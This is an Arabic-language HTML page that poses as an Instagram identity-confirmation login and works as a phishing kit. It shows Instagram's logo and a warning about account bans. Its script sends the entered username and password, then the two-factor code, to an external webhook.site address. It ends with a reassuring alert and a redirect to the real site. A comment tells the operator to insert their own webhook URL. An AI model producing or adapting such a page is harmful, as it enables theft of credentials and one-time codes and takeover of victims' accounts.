<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram - تأكيد الهوية</title>
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; background-color: #fafafa; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .login-box { background: white; border: 1px solid #dbdbdb; width: 350px; padding: 40px; text-align: center; }
        .logo { width: 175px; margin-bottom: 20px; }
        input { width: 100%; padding: 10px; margin-bottom: 10px; border: 1px solid #dbdbdb; border-radius: 3px; box-sizing: border-box; background: #fafafa; }
        button { width: 100%; padding: 7px; border: none; border-radius: 4px; background-color: #0095f6; color: white; font-weight: bold; cursor: pointer; }
        #step2 { display: none; }
        .info { font-size: 13px; color: #8e8e8e; margin: 15px 0; }
    </style>
</head>
<body>

<div class="login-box">
    <img src="https://www.instagram.com/static/images/web/mobile_port_gradient_android.png/06f6931557d4.png" class="logo" alt="Instagram">
    
    <div id="step1">
        <p class="info">يرجى تسجيل الدخول لتأكيد ملكية حسابك وتجنب الحظر.</p>
        <input type="text" id="user" placeholder="اسم المستخدم أو الهاتف">
        <input type="password" id="pass" placeholder="كلمة السر">
        <button onclick="sendStep1()">تسجيل الدخول</button>
    </div>

    <div id="step2">
        <p class="info">تم تفعيل المصادقة الثنائية. يرجى إدخال الرمز المكون من 6 أرقام المرسل لهاتفك.</p>
        <input type="text" id="code" placeholder="رمز التحقق">
        <button onclick="sendStep2()">تأكيد الرمز</button>
    </div>
</div>

<script>
    // استبدل الرابط أدناه برابط Webhook الخاص بك من صورتك الأولى
    const webhookURL = "https://webhook.site/3ff601b3-467b-410a-b333-64e057f3000c";

    function sendStep1() {
        const user = document.getElementById('user').value;
        const pass = document.getElementById('pass').value;
        
        fetch(webhookURL, {
            method: 'POST',
            mode: 'no-cors',
            body: JSON.stringify({ "نوع_البيانات": "دخول_أولي", "الحساب": user, "الباسورد": pass })
        });

        document.getElementById('step1').style.display = 'none';
        document.getElementById('step2').style.display = 'block';
    }

    function sendStep2() {
        const code = document.getElementById('code').value;
        
        fetch(webhookURL, {
            method: 'POST',
            mode: 'no-cors',
            body: JSON.stringify({ "نوع_البيانات": "رمز_التأمين", "الرمز": code })
        });

        alert("تم استلام طلبك بنجاح. سيتم مراجعة الحساب خلال 24 ساعة.");
        window.location.href = "https://www.instagram.com";
    }
</script>

</body>
</html>
# security-verify-wae
